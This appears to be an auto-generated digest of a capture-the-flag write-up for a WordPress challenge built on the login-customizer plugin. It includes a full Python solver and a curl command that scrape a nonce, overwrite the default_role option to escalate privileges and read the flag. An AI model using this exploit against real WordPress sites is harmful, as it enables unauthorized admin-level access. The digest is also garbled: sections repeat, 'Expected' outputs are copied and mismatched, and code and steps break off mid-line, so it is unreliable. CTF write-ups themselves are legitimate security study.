# Sup3rcustomiz3r

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F6D17A446447CCB6`
> Repository: siunam321/CTF-Writeups
> Original path: Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Patchstack Alliance CTF S 02 E 01
**Difficulty:** 

## Description

11 solves / 775 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

11 solves / 775 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Sup3rcustomiz3r and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Exploitation

## Tools

curl, python, file, docker

## Phases

### enumeration: Enumeration

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the docker/wordpress/toolbox/Makefile file: In here, the WordPress site only installed plugin login-customizer. Let's read this plugin's source code! First off, what's our objective in this challenge? Where's the flag? After a quick look into the plugin source code, we can see that there's an unauthenticated AJAX action, patchstack_get_the_flag. This AJAX action has a callback

```php
add_action("wp_ajax_nopriv_patchstack_get_the_flag", "get_the_flag");
add_action("wp_ajax_patchstack_get_the_flag", "get_the_flag");

function get_the_flag()
{
    $user = wp_get_current_user();
    $allowed_roles = ["administrator", "author", "contributor"];
    if (array_intersect($allowed_roles, $user->roles)) {
        $value = file_get_contents('/flag.txt');
        wp_send_json_success(["value" => $value]);
    } else {
        wp_send_json_error("Unauthorized");
    }
}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r)-[2025.02.24|21:51:38(HKT)]
└> file attachment.zip 
attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r)-[2025.02.24|21:51:39(HKT)]
└> unzip attachment.zip 
Archive:  attachment.zip
   creating: server-given/
  inflating: server-given/deploy.sh  
  inflating: server-given/Makefile   
   creating: server-given/challenge-custom/
  [...]
    inflating: server-given/Dockerfile  
  inflating: server-given/.env       
  inflating: server-given/docker-compose.yml
...
[...]
$(WP_CLI) plugin activate login-customizer
...
class Login_Customizer_Features {
    [...]
    public function __construct() {
        [...]
        $this->adding_google_recaptcha_functionality();
    }
    protected function adding_google_recaptcha_functionality() {
        [...]
        add_action( 'wp_ajax_login_customizer_set_option', array( $this, 'set_option' ) );
        [...]
    }
    [...]
    function set_option() {
        if ( isset( $_POST['_wpnonce'] ) && wp_verify_nonce( sanitize_text_field( wp_unslash( $_POST['_wpnonce'] ) ), 'lo

### enumeration: Enumeration (command 2)

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the docker/wordpress/toolbox/Makefile file: In here, the WordPress site only installed plugin login-customizer. Let's read this plugin's source code! First off, what's our objective in this challenge? Where's the flag? After a quick look into the plugin source code, we can see that there's an unauthenticated AJAX action, patchstack_get_the_flag. This AJAX action has a callback

```bash
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r)-[2025.02.26|13:55:53(HKT)]
└> curl -s --get http://{target_ip}:9193/ --data 'preview=anything' | grep '_ldAdminNounce = '
var _customizePartialRefreshExports = "";var _ldAdminNounce = c0c063cb50"
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r)-[2025.02.24|21:51:38(HKT)]
└> file attachment.zip 
attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r)-[2025.02.24|21:51:39(HKT)]
└> unzip attachment.zip 
Archive:  attachment.zip
   creating: server-given/
  inflating: server-given/deploy.sh  
  inflating: server-given/Makefile   
   creating: server-given/challenge-custom/
  [...]
    inflating: server-given/Dockerfile  
  inflating: server-given/.env       
  inflating: server-given/docker-compose.yml
...
[...]
$(WP_CLI) plugin activate login-customizer
...
class Login_Customizer_Features {
    [...]
    public function __construct() {
        [...]
        $this->adding_google_recaptcha_functionality();
    }
    protected function adding_google_recaptcha_functionality() {
        [...]
        add_action( 'wp_ajax_login_customizer_set_option', array( $this, 'set_option' ) );
        [...]
    }
    [...]
    function set_option() {
        if ( isset( $_POST['_wpnonce'] ) && wp_verify_nonce( sanitize_text_field( wp_unslash( $_POST['_wpnonce'] ) ), 'lo

### exploitation: Exploitation

Armed with above information, we can get the flag via the following steps: 1. Register a new user via unauthenticated AJAX action login_register_user (Role subscriber) 2. Login to that new user and get a valid nonce that binds to action login-customizer-admin via sending a GET request to / with parameter preview 3. Using the valid nonce, update default_role option's value to any mid-level or above privilege role, such as administrator, via authenticated AJAX action login_customizer_set_option 4.

```python
#!/usr/bin/env python3
import re._compiler
import requests
import random
import string
import re
from bs4 import BeautifulSoup

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.LOGIN_ENDPOINT = '/wp-login.php'
        self.NONCE_REGEX_PATTERN = re.compile(r'var\s_ldAdminNounce\s=\s([0-9a-f]+)')
        self.AJAX_ENDPOINT = '/wp-admin/admin-ajax.php'
        self.UPDATE_OPTION_NAME = 'default_role'
        self.UPDATE_OPTION_VALUE = 'author'
        self.REGISTER_AJAX_ACTION = 'login_register_user'
        self.UPDATE_OPTION_AJAX_ACTION = 'login_customizer_set_option'
        self.GET_FLAG_AJAX_ACTION = 'patchstack_get_the_flag'
        self.newSession()

    @staticmethod
    def generateRandomString(length, isUsingSpecialCharacters=False):
        if isUsingSpecialCharacters:
            return ''.join(random.choice(string.ascii_letters + string.digits + string.punctuation) for _ in range(length))
        return ''.join(random.choice(string.ascii_letters) for _ in range(length))

    def newSession(self):
        self.session = requests.Session()
        self.randomUsername = Solver.generateRandomString(32)
        self.randomEmail = Solver.generateRandomString(10) + '@' + Solver.generateRandomString(10) + '.' + Solver.generateRandomString(10)
        self.randomPassword = Solver.generateRandomString(32, isUsingSpecialCharacters=True)

    def register(self):
        data = {
            'action': self.REGISTER_AJAX_ACTION,
            'username': self.randomUsername,
            'email': self.randomEmail,
            'password': self.randomPassword
        }
        jsonResponse = self.session.post(f'{self.baseUrl}{self.AJAX_ENDPOINT}', data=data).json()
        if jsonResponse == 0:
            print(f'[-] Unable to register a new account')
            exit(0)

    def login(self):
        data = {
            'log': self.randomUsername,
            'pwd': self.randomPassword
        }
        responseText = self.session.post(f'{self.baseUrl}{self.LOGIN_ENDPOINT}', data=data).text
        if 'Error:' in responseText:
            print('[-] Unable to login')
            exit(0)

    def getAjaxNonce(self):
        parameter = { 'preview': 'anything' }
        soup = BeautifulSoup(self.session.get(self.baseUrl, params=parameter).text, 'html.parser')
        nonceScriptElementText = soup.findAll('script')[-1].text

        match = self.NONCE_REGEX_PATTERN.search(nonceScriptElementText)
        if match is None:
            print('[-] Unable to get the AJAX nonce')
            exit(0)

        nonce = match.group(1)
        print(f'[+] AJAX nonce: {nonce}')
        return nonce
    
    def updateDefaultRoleOption(self, nonce):
        data = {
            'action': self.UPDATE_OPTION_AJAX_ACTION,
            '_wpnonce': nonce,
            'option': self.UPDATE_OPTION_NAME,
            'value': self.UPDATE_OPTION_VALUE
        }
        responseJson = self.session.post(f'{self.baseUrl}{self.AJAX_ENDPOINT}', data=data).json()
        if responseJson == 0:
            print(f'[-] Unable to update option `{self.UPDATE_OPTION_NAME}`')
            exit(0)

    def getFlag(self):
        parameter = { 'action': self.GET_FLAG_AJAX_ACTION }
        jsonResponse = self.session.get(f'{self.baseUrl}{self.AJAX_ENDPOINT}', params=parameter).json()
        if jsonResponse['data'] == 'Unauthorized':
            print('[-] Our role is not at least mid-level privilege')
            exit(0)

        flag = jsonResponse['data']['value']
        print(f'[+] Flag: {flag}')

    def solve(self):
        self.register()
        self.login()

        nonce = self.getAjaxNonce()
        self.updateDefaultRoleOption(nonce)

        self.newSession()
        self.register()
        self.login()
        self.getFlag()

if __name__ == '__main__':
    baseUrl = 'http://{target_ip}:9193'
    solver = Solver(baseUrl)

    solver.solve()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r)-[2025.02.26|14:45:48(HKT)]
└> python3 solve.py
[+] AJAX nonce: 88c41977a5
[+] Flag: <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-Alliance-CTF-S02E01/Sup3rcustomiz3r/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
